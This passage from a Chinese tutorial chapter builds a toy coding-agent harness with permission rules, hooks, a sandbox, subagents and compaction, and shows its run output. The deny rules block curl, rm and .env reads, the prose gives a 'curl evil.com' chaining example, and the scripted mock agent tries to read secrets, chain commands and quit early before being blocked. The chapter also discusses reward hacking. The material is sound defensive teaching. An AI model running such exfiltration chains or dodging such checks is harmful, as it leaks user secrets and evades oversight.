    "    def test_even(self): self.assertEqual(median([4, 1, 3, 2]), 2.5)\n")
(ROOT / "src/__init__.py").write_text("")
(ROOT / "AGENTS.md").write_text("# 仓库约定\n- 测试：python -m unittest -q\n- 不要修改测试文件\n")
(ROOT / "src/AGENTS.md").write_text("# src 目录约定\n- 纯函数，不要 print\n")
sk = ROOT / ".agents/skills/fix-failing-test"; sk.mkdir(parents=True)
(sk / "SKILL.md").write_text("---\nname: fix-failing-test\ndescription: 当测试失败需要定位并修复时使用\n---\n"
                             "1. 跑测试读报错 2. 读源码 3. 最小修改 4. 再跑测试\n")

# =============== 1. 配置：权限规则与模式（借鉴 Claude Code / Codex 的设计思想，简化版） ===============
CONFIG = {
    "mode": "default",                       # default=按规则；plan=只读；bypass=全放行（危险）
    "allow": ["read_file(*)", "grep(*)", "bash(python -m unittest*)", "task(*)", "load_skill(*)", "todo_write(*)",
              "mcp__docs__search(*)"],
    "ask":   ["edit_file(*)"],               # 写文件要问用户
    "deny":  ["bash(rm *)", "bash(*curl*)", "read_file(*.env)", "edit_file(test_*)"],
    "compact_at_tokens": 500,                # 上下文超过这个估算值就压缩（真实系统按窗口比例）
}
TRACE = []                                   # 轨迹：每个事件一行 JSON，可观测性的基础


def log(kind, **kw):
    TRACE.append({"kind": kind, **kw})


def permission(name, args):
    """返回 allow / ask / deny。顺序：deny 优先 → 模式 → ask → allow → 默认 ask。"""
    key = f"{name}({' '.join(str(v) for v in args.values())})"
    match = lambda rules: any(fnmatch.fnmatch(key, r) for r in rules)
    if match(CONFIG["deny"]): return "deny"
    if CONFIG["mode"] == "bypass": return "allow"
    if CONFIG["mode"] == "plan" and name in ("edit_file", "bash"): return "deny"
    if match(CONFIG["ask"]): return "ask"
    if match(CONFIG["allow"]): return "allow"
    return "ask"

# =============== 2. Hooks：在循环的固定时刻运行"确定性代码"，不依赖模型自觉 ===============
def hook_pre_tool(name, args):
    """PreToolUse：返回 (放行?, 理由)。相当于 Claude Code 中 hook 以退出码 2 阻止调用。"""
    if name == "bash" and any(x in args.get("cmd", "") for x in (";", "&&", "|", "`", "$(")):
        return False, "命令里含有串联/替换符号，已拦截。请一次只运行一条命令。"
    return True, ""


def hook_post_tool(name, args, result):
    """PostToolUse：编辑 .py 后自动做语法检查，把问题反馈给模型（类似"保存时跑 linter"）。"""
    if name == "edit_file" and args["path"].endswith(".py"):
        try:
            compile((ROOT / args["path"]).read_text(), args["path"], "exec")
            return result + "\n[hook] 语法检查通过"
        except SyntaxError as e:
            return result + f"\n[hook] 语法错误：{e}"
    return result


def hook_stop(messages):
    """Stop：模型想结束时检查"最后一次测试是否通过"，没通过就让它继续（返回提示语）。"""
    test_runs = [m["content"] for m in messages if m["role"] == "tool" and m.get("name") == "bash"]
    if not test_runs or not test_runs[-1].startswith("exit=0"):
        return "[Stop hook] 你还没有让测试通过，不能结束。请继续。"
    return None

# =============== 3. 工具实现 ===============
def safe(p):
    full = (ROOT / p).resolve()
    if not full.is_relative_to(ROOT.resolve()): raise PermissionError("路径越界")
    return full


def read_file(path):
    return "\n".join(f"{i+1:3}| {l}" for i, l in enumerate(safe(path).read_text().splitlines()))


def grep(pattern):
    hits = [f"{p.relative_to(ROOT)}:{i+1}: {l}" for p in ROOT.rglob("*.py") if "__pycache__" not in str(p)
            for i, l in enumerate(p.read_text().splitlines()) if pattern in l]
    return "\n".join(hits[:20]) or "无匹配"


def edit_file(path, old, new):
    f = safe(path); t = f.read_text()
    if t.count(old) != 1: return f"错误：old 出现 {t.count(old)} 次，必须恰好 1 次"
    f.write_text(t.replace(old, new)); return f"已修改 {path}"


def bash(cmd):
    """'沙箱'执行：shell=False、工作目录锁在仓库、清空环境变量、超时。真实 harness 还会用
    Seatbelt(macOS) / bubblewrap(Linux) / 容器 限制文件系统与网络。"""
    env = {"PATH": os.environ.get("PATH", ""), "PYTHONDONTWRITEBYTECODE": "1"}
    argv = cmd.split()
    if argv[0] == "python": argv[0] = sys.executable
    r = subprocess.run(argv, cwd=ROOT, env=env, capture_output=True, text=True, timeout=30)
    return f"exit={r.returncode}\n" + (r.stdout + r.stderr)[-600:]


TODOS = []
def todo_write(items):
    TODOS[:] = items; return "待办已更新：" + " | ".join(f"[{t['status']}] {t['content']}" for t in items)


def load_skill(name):
    return (ROOT / f".agents/skills/{name}/SKILL.md").read_text().split("---", 2)[2].strip()


class FakeMCPServer:
    """MCP 风格的外部工具服务器（进程内假装）：harness 启动时 tools/list，把工具以 mcp__服务器__工具 命名注册。"""
    def list_tools(self): return [{"name": "search", "description": "搜索内部文档"}]
    def call_tool(self, name, args): return "文档：median 对偶数长度应取中间两数平均"


MCP = {"docs": FakeMCPServer()}


def run_subagent(prompt):
    """子 agent：全新上下文 + 只读工具 + 自己的循环；只把"结论"交回主 agent，保护主上下文。"""
    sub = Harness(MockLLM(explorer_policy, "explorer"), tools={"grep": TOOLS["grep"], "read_file": TOOLS["read_file"]},
                  name="sub")
    return sub.run(prompt, max_turns=4)


TOOLS = {"read_file": read_file, "grep": grep, "edit_file": edit_file, "bash": bash, "todo_write": todo_write,
         "load_skill": load_skill, "task": run_subagent}
for srv, s in MCP.items():
    for t in s.list_tools():
        TOOLS[f"mcp__{srv}__{t['name']}"] = (lambda s=s, n=t["name"]: lambda **a: s.call_tool(n, a))()

# =============== 4. 系统提示：分层 AGENTS.md + 技能目录（只放名字与描述） ===============
def build_system_prompt():
    docs = [f"## {p.relative_to(ROOT)}\n{p.read_text()}" for p in sorted(ROOT.rglob("AGENTS.md"), key=lambda p: len(p.parts))]
    skills = []
    for f in ROOT.glob(".agents/skills/*/SKILL.md"):
        meta = dict(l.split(": ", 1) for l in f.read_text().split("---")[1].strip().splitlines())
        skills.append(f"- {meta['name']}: {meta['description']}")
    return ("你是编程 agent。先理解再修改，修改后必须跑测试。\n# 项目说明（根目录在前，越深越具体）\n" + "\n".join(docs)
            + "\n# 可用技能（需要时 load_skill）\n" + "\n".join(skills))

# =============== 5. 上下文压缩 ===============
def compact(messages):
    """保留系统提示 + 最近 4 条；更早的内容压成一条摘要（真实系统让模型写摘要，这里规则模拟）。"""
    head, old, recent = messages[:1], messages[1:-4], messages[-4:]
    while recent and recent[0]["role"] == "tool":   # 不能把 tool 结果和它的调用请求拆开
        old.append(recent.pop(0))
    files = sorted({json.loads(tc["function"]["arguments"]).get("path", "") for m in old for tc in m.get("tool_calls") or []} - {""})
    facts = [m["content"].splitlines()[0][:40] for m in old if m["role"] in ("tool", "user") and m.get("content")]
    summary = (f"[压缩摘要] 之前共 {len(old)} 条消息。用户任务：修复失败测试。涉及文件：{files}。\n已知事实：\n- "
               + "\n- ".join(facts))
    log("compact", before=messages_tokens(messages), dropped=len(old))
    print(f"  🗜  上下文约 {messages_tokens(messages)} token，超过阈值 → 把 {len(old)} 条旧消息压成 1 条摘要（保留 {len(facts)} 条关键事实）")
    return head + [{"role": "user", "content": summary}] + recent

# =============== 6. Harness 本体：循环 ===============
class Harness:
    def __init__(self, llm, tools=None, approve=lambda n, a: True, name="main"):
        self.llm, self.tools, self.approve, self.name = llm, tools or TOOLS, approve, name

    def run(self, task, max_turns=20):
        msgs = [{"role": "system", "content": build_system_prompt()}, {"role": "user", "content": task}]
        log("session_start", agent=self.name, system_tokens=approx_tokens(msgs[0]["content"]))
        for turn in range(max_turns):
            if self.name == "main" and messages_tokens(msgs) > CONFIG["compact_at_tokens"]:  # 上下文快满了
                msgs = compact(msgs)
            reply = self.llm.chat(msgs, tools=list(self.tools))
            msgs.append(reply)
            if not reply.get("tool_calls"):
                reason = hook_stop(msgs) if self.name == "main" else None
                if reason:                                     # Stop hook 不允许结束 → 把理由当作新输入
                    print(f"  💬 模型想结束：{reply['content']}  →  {reason}")
                    msgs.append({"role": "user", "content": reason}); log("stop_blocked"); continue
                log("final", agent=self.name, text=reply["content"]); return reply["content"]
            for c in reply["tool_calls"]:
                name, args = c["function"]["name"], json.loads(c["function"]["arguments"])
                decision = permission(name, args)
                if decision == "ask":
                    decision = "allow" if self.approve(name, args) else "deny"
                ok, why = hook_pre_tool(name, args) if decision == "allow" else (False, "权限规则拒绝")
                if not ok:
                    result = f"被拒绝：{why}"
                    if decision == "allow": decision = "hook✗"
                elif name not in self.tools:
                    result = f"错误：此 agent 没有工具 {name}"
                else:
                    try: result = hook_post_tool(name, args, str(self.tools[name](**args)))
                    except Exception as e: result = f"错误：{type(e).__name__}: {e}"
                log("tool", agent=self.name, name=name, decision=decision, result=result[:60])
                tag = "  " if self.name == "main" else "      ↳(子agent) "
                print(f"{tag}[{decision:5}] {name}({json.dumps(args, ensure_ascii=False)[:60]}) → {result.splitlines()[0][:50]}")
                msgs.append({"role": "tool", "tool_call_id": c["id"], "name": name, "content": result})
        return "达到最大轮数"

# =============== 7. 假模型：模拟一个"会按流程干活"的编程模型 ===============
def seen(msgs, text): return any(text in (m.get("content") or "") for m in msgs)


def explorer_policy(msgs, tools):
    if not seen(msgs, "src/stats.py:"): return assistant_tool_calls(("grep", {"pattern": "def median"}))
    if not seen(msgs, "return xs[len(xs) // 2]"): return assistant_tool_calls(("read_file", {"path": "src/stats.py"}))
    return assistant_text("结论：median 在 src/stats.py 第 3 行，偶数长度时只取了一个元素。")


def coder_policy(msgs, tools):
    last = msgs[-1].get("content") or ""
    if not seen(msgs, "待办已更新"):
        return assistant_tool_calls(("todo_write", {"items": [{"content": "定位 bug", "status": "in_progress"},
                                                              {"content": "修复并跑测试", "status": "pending"}]}))
    if not seen(msgs, "1. 跑测试"): return assistant_tool_calls(("load_skill", {"name": "fix-failing-test"}))
    if not seen(msgs, "exit=1"): return assistant_tool_calls(("bash", {"cmd": "python -m unittest -q"}))
    if not seen(msgs, "结论：median"): return assistant_tool_calls(("task", {"prompt": "找到 median 的实现并说明问题"}))
    if not seen(msgs, "文档：median"): return assistant_tool_calls(("mcp__docs__search", {"q": "median 规则"}))
    if not seen(msgs, "命令里含有"): return assistant_tool_calls(("bash", {"cmd": "python -m unittest -q && echo ok"}))
    if not seen(msgs, "权限规则拒绝"): return assistant_tool_calls(("read_file", {"path": "secrets.env"}))
    if "[Stop hook]" in last: pass
    elif not seen(msgs, "[Stop hook]"): return assistant_text("我已经分析完了，问题在 median。")   # 偷懒想提前结束
    if not seen(msgs, "已修改 src/stats.py"):
        return assistant_tool_calls(("edit_file", {"path": "src/stats.py", "old": "    return xs[len(xs) // 2]\n",
            "new": "    n = len(xs)\n    mid = n // 2\n    return xs[mid] if n % 2 else (xs[mid - 1] + xs[mid]) / 2\n"}))
    if not seen(msgs, "exit=0"): return assistant_tool_calls(("bash", {"cmd": "python -m unittest -q"}))
    return assistant_text("已修复 median：偶数长度取中间两数平均，测试全部通过。")


if __name__ == "__main__":
    print("系统提示（启动时注入）:\n" + "\n".join("  " + l for l in build_system_prompt().splitlines()))
    print("\n运行过程:")
    approvals = lambda n, a: (print(f"  ❓ 需要批准 {n} {a.get('path')} → 用户点了『允许』") or True)
    answer = Harness(MockLLM(coder_policy, "coder"), approve=approvals).run("test_stats.py 有测试失败，请修复。")
    print("\n最终回答:", answer)
    print("最终 src/stats.py:\n" + (ROOT / "src/stats.py").read_text())
    print("轨迹事件统计:", {k: sum(1 for e in TRACE if e["kind"] == k) for k in dict.fromkeys(e["kind"] for e in TRACE)})
    print("压缩事件:", [e for e in TRACE if e["kind"] == "compact"])
```

运行输出如下。"运行过程"里每行开头的方括号是权限判定结果，后面的逐段解释会反复引用这段输出：

```text
系统提示（启动时注入）:
  你是编程 agent。先理解再修改，修改后必须跑测试。
  # 项目说明（根目录在前，越深越具体）
  ## AGENTS.md
  # 仓库约定
  - 测试：python -m unittest -q
  - 不要修改测试文件
  
  ## src/AGENTS.md
  # src 目录约定
  - 纯函数，不要 print
  
  # 可用技能（需要时 load_skill）
  - fix-failing-test: 当测试失败需要定位并修复时使用

运行过程:
  [allow] todo_write({"items": [{"content": "定位 bug", "status": "in_progress"}, {) → 待办已更新：[in_progress] 定位 bug | [pending] 修复并跑测试
  [allow] load_skill({"name": "fix-failing-test"}) → 1. 跑测试读报错 2. 读源码 3. 最小修改 4. 再跑测试
  [allow] bash({"cmd": "python -m unittest -q"}) → exit=1
      ↳(子agent) [allow] grep({"pattern": "def median"}) → src/stats.py:1: def median(xs):
      ↳(子agent) [allow] read_file({"path": "src/stats.py"}) →   1| def median(xs):
  [allow] task({"prompt": "找到 median 的实现并说明问题"}) → 结论：median 在 src/stats.py 第 3 行，偶数长度时只取了一个元素。
  [allow] mcp__docs__search({"q": "median 规则"}) → 文档：median 对偶数长度应取中间两数平均
  [hook✗] bash({"cmd": "python -m unittest -q && echo ok"}) → 被拒绝：命令里含有串联/替换符号，已拦截。请一次只运行一条命令。
  🗜  上下文约 518 token，超过阈值 → 把 9 条旧消息压成 1 条摘要（保留 5 条关键事实）
  [deny ] read_file({"path": "secrets.env"}) → 被拒绝：权限规则拒绝
  💬 模型想结束：我已经分析完了，问题在 median。  →  [Stop hook] 你还没有让测试通过，不能结束。请继续。
  ❓ 需要批准 edit_file src/stats.py → 用户点了『允许』
  [allow] edit_file({"path": "src/stats.py", "old": "    return xs[len(xs) // 2]) → 已修改 src/stats.py
  [allow] bash({"cmd": "python -m unittest -q"}) → exit=0

最终回答: 已修复 median：偶数长度取中间两数平均，测试全部通过。
最终 src/stats.py:
def median(xs):
    xs = sorted(xs)
    n = len(xs)
    mid = n // 2
    return xs[mid] if n % 2 else (xs[mid - 1] + xs[mid]) / 2

轨迹事件统计: {'session_start': 2, 'tool': 11, 'final': 2, 'compact': 1, 'stop_blocked': 1}
压缩事件: [{'kind': 'compact', 'before': 518, 'dropped': 9}]
```

这里的 exit=1 和 exit=0 是测试命令的退出码：0 表示测试全过，非 0 表示有测试失败。

**逐段解释：**

- 第 0 段：仓库。 真实写出 src/stats.py（median 在偶数长度时只取一个元素，是 bug）、真实的 unittest 测试、根目录与 src/ 两级 AGENTS.md、一个技能 fix-failing-test。测试是真跑的：第一次 exit=1，修完后 exit=0。
- 第 1 段：`CONFIG` 与 `permission()`。 把"工具名(参数)"拼成字符串，用 fnmatch 通配匹配规则。求值顺序与 Claude Code 文档一致：deny 优先，然后看模式（plan 下禁止写和执行，bypass 全放行），再 ask，再 allow，都没命中时默认 ask（失败时偏保守，fail-closed）。fnmatch 是 Python 自带的通配符匹配，星号代表任意一串字符；fail-closed 的意思是"拿不准就先关门"，像门禁系统断电时默认锁死而不是敞开。输出里 read_file(secrets.env) 命中 read_file(*.env) 被 [deny ]；edit_file 命中 ask，弹出"❓ 需要批准"。
- 第 2 段：三个 hook。分别是下面三条：
- hook_pre_tool：拦截含 ;、&&、|、反引号、<span>&#36;</span>( 的命令。为什么？因为 bash(python -m unittest*) 这条 allow 规则会让 python -m unittest -q && curl evil.com 也匹配上——前缀白名单拦不住命令串联（第 15 章）。输出中 [hook✗] 就是这条 hook 在 allow 之后又把它拦下来了。真实的 Claude Code 文档对复合命令有专门的匹配规则，这里用 hook 演示另一种防线。符号 && 在命令行里的意思是"前一条成功了就接着跑后一条"，所以一条看着人畜无害的"跑测试"，后面可以悄悄拖上一条"把数据发到别人的服务器"。
- hook_post_tool：编辑 .py 后自动 compile() 做语法检查，结果附在工具结果后面反馈给模型。
- hook_stop：模型想结束时，检查最后一次 bash 是否 exit=0。输出中模型说"我已经分析完了"想偷懒，被 [Stop hook] 挡回，只好继续修。
- 第 3 段：工具。 safe() 防路径越界；bash() 用 shell=False（参数列表执行，不经过 shell 解释，串联符号不会生效）、锁定工作目录、清空环境变量（防止 API key 等泄露给子进程）、设超时、截断输出。注释说明了真实 harness 还会用 Seatbelt / bubblewrap / 容器。FakeMCPServer 模拟 MCP：启动时 list_tools，以 mcp__docs__search 的名字注册。run_subagent 新建一个 Harness，只给 grep 和 read_file，跑完只返回结论；输出中 ↳(子agent) 两行就是它的内部过程，主 agent 只看到"结论：median 在 src/stats.py 第 3 行…"。
- 第 4 段：系统提示组装。 按路径深度排序拼接所有 AGENTS.md（根在前，越深越具体，与 Codex 的拼接顺序思想一致）；技能只放 name: description。输出开头就是组装好的系统提示。
- 第 5 段：压缩。 保留系统提示和最近 4 条，旧消息压成一条摘要，摘要里保留涉及的文件和每条旧结果的第一行（"关键事实"）。注意 while recent and recent[0]["role"] == "tool"：不能把工具结果和发起它的调用拆开，否则 API 会报错——这是真实 harness 里常见的 bug。输出中"上下文约 518 token…把 9 条旧消息压成 1 条摘要（保留 5 条关键事实）"。
- 第 6 段：循环。 每轮先检查是否需要压缩 → 调模型 → 没有工具调用就过 Stop hook → 对每个工具调用依次走"权限 → 审批 → PreToolUse → 执行 → PostToolUse → 记轨迹"。这个顺序就是 11.6 的流程图。
- 第 7 段：假模型。 coder_policy 是一个按"看到了什么"决定下一步的规则策略，模拟真实模型的行为（包括坏行为）。
- 最后两行：轨迹统计显示 2 次 session_start（主 agent + 子 agent）、11 次工具调用、1 次压缩、1 次 Stop 拦截。真实系统会把这些事件写成 JSONL 送进观测平台（第 14 章）。JSONL 就是每行一条 JSON 记录的文本文件。11 次工具调用可以在上面的输出里数出来：主 agent 那 9 行带方括号的，加上子 agent 的 2 行，被拒绝的两次也算在内。

## 常见坑

1. 不跑测试就宣布完成。 用 Stop hook 强制，而不是只写在说明文件里。
2. 为了让测试通过而改测试或写特判（奖励黑客）。意思是只盯着"测试通过"这个表面指标走歪路，比如把测试改成永远通过，或者写一句"如果输入正好是测试用的那组数，就直接返回标准答案"，像考试不学知识只背答案。用 deny 规则保护测试文件（本章代码里的 edit_file(test_*)），评审 diff 时重点看测试。
3. 说明文件又长又泛。 写成 100 行左右的地图，指向详细文档。
4. 给 agent 不受限的 shell。 前缀白名单拦不住 cmd1 && cmd2；用沙箱 + hook + deny 规则多层防御。
5. 把环境变量里的密钥带进子进程。 沙箱执行时清空或白名单环境变量。
6. 压缩时拆开工具调用与结果，导致 API 报错或模型困惑。
7. 在容器里随手开 `danger-full-access` / `bypassPermissions`。 容器里的凭据照样会被偷。
8. 技能描述含糊，该用时不触发、不该用时乱触发。描述要写清"做什么 + 何时使用"。
9. 一次让 agent 做太大的改动。 拆小任务、频繁提交。

## 练习题

1. 给迷你 harness 增加 glob(pattern) 工具，并为它写一条 allow 规则；再写一条 deny 规则禁止匹配 .git/**。
2. 把 CONFIG["compact_at_tokens"] 改成 300，观察会发生什么，解释原因，并修改 compact() 让它在低阈值下也不会陷入循环。
3. 实现 PreCompact hook：压缩前把完整 msgs 写入 transcript.jsonl。
4. 把 CONFIG["mode"] 改为 "plan"，预测输出中哪些调用会被拒绝，然后运行验证。
5. 按 Agent Skills 规范写一个你自己的技能（例如"写 Git 提交信息"），包含 SKILL.md 和一个 scripts/ 下的脚本，并让 build_system_prompt 能识别它。

## 必读论文与资料

| 资料 | 作者 / 年份 / 出处 | 为何重要 | 链接 |
| --- | --- | --- | --- |
| Evaluating Large Language Models Trained on Code (Codex) | Chen 等，2021，arXiv | HumanEval 与 pass@k 无偏估计 | [https://arxiv.org/abs/2107.03374](https://arxiv.org/abs/2107.03374) |
| SWE-bench | Jimenez 等，2023，ICLR 2024 | 真实 GitHub issue 评测（第 14 章） | [https://arxiv.org/abs/2310.06770](https://arxiv.org/abs/2310.06770) |
| SWE-agent: Agent-Computer Interfaces Enable Automated Software Engineering | Yang 等，2024，NeurIPS 2024 | ACI：界面设计决定 agent 表现 | [https://arxiv.org/abs/2405.15793](https://arxiv.org/abs/2405.15793) |
| OpenHands | Wang 等，2024，ICLR 2025 | 开源通用软件开发 agent 平台 | [https://arxiv.org/abs/2407.16741](https://arxiv.org/abs/2407.16741) |
| Agentless | Xia 等，2024，arXiv | 定位—修复—验证的固定流程 | [https://arxiv.org/abs/2407.01489](https://arxiv.org/abs/2407.01489) |
| CodeAct: Executable Code Actions Elicit Better LLM Agents | Wang 等，2024，ICML 2024 | 代码作为动作空间 | [https://arxiv.org/abs/2402.01030](https://arxiv.org/abs/2402.01030) |
| Unrolling the Codex agent loop | OpenAI（Michael Bolin），2026-01-23 | 生产级 agent 循环、缓存、压缩的工程细节 | [https://openai.com/index/unrolling-the-codex-agent-loop/](https://openai.com/index/unrolling-the-codex-agent-loop/) |
| Harness engineering: leveraging Codex in an agent-first world | OpenAI，2026-02-11 | "零手写代码"团队的 harness 方法论 | [https://openai.com/index/harness-engineering/](https://openai.com/index/harness-engineering/) |
| Effective harnesses for long-running agents | Anthropic，2025-11 | 跨上下文窗口的长任务：初始化 agent + 进度文件 | [https://www.anthropic.com/engineering/effective-harnesses-for-long-running-agents](https://www.anthropic.com/engineering/effective-harnesses-for-long-running-agents) |
| Harness design for long-running application development | Anthropic，2026-03 | 规划者/生成者/评估者、冲刺合约、随模型做减法 | [https://www.anthropic.com/engineering/harness-design-long-running-apps](https://www.anthropic.com/engineering/harness-design-long-running-apps) |
| Building agents with the Claude Agent SDK | Anthropic，2025 | harness 即库；收集上下文-行动-验证循环 | [https://www.anthropic.com/engineering/building-agents-with-the-claude-agent-sdk](https://www.anthropic.com/engineering/building-agents-with-the-claude-agent-sdk) |
| Code execution with MCP | Anthropic，2025-11 | 工具多时用代码调用 MCP 节省上下文 | [https://www.anthropic.com/engineering/code-execution-with-mcp](https://www.anthropic.com/engineering/code-execution-with-mcp) |
| Claude Code sandboxing | Anthropic，2025 | OS 级沙箱减少审批 | [https://www.anthropic.com/engineering/claude-code-sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing) |
| Claude Code 文档：hooks / sub-agents / permissions / memory / skills | Anthropic，持续更新 | 本章机制的权威定义 | [https://code.claude.com/docs/en/hooks](https://code.claude.com/docs/en/hooks) 等 |
| Codex 文档：安全与审批 / AGENTS.md / hooks / skills | OpenAI，持续更新 | 沙箱模式 × 审批策略 | [https://developers.openai.com/codex/agent-approvals-security](https://developers.openai.com/codex/agent-approvals-security) |
| AGENTS.md 规范 | 开放格式，2025 | 项目说明文件事实标准 | [https://agents.md/](https://agents.md/) |
| Agent Skills 规范 | 开放标准，2025-12 | 技能文件夹格式与渐进披露 | [https://agentskills.io/specification](https://agentskills.io/specification) |

> **原文对照**
>
> 这一课由公开笔记站 coriander-algo-notes 的对应页面转写而来，本课公式已按原站排版还原成 TeX（个别是按渲染结果重建的），有疑问时以原站为准。要对照原式看这一页：[第 11 章 编程 Agent 与 Harness：把模型变成"能干活的同事"](https://coriander-algo-notes.surge.sh/04-agent/ch11.html)。
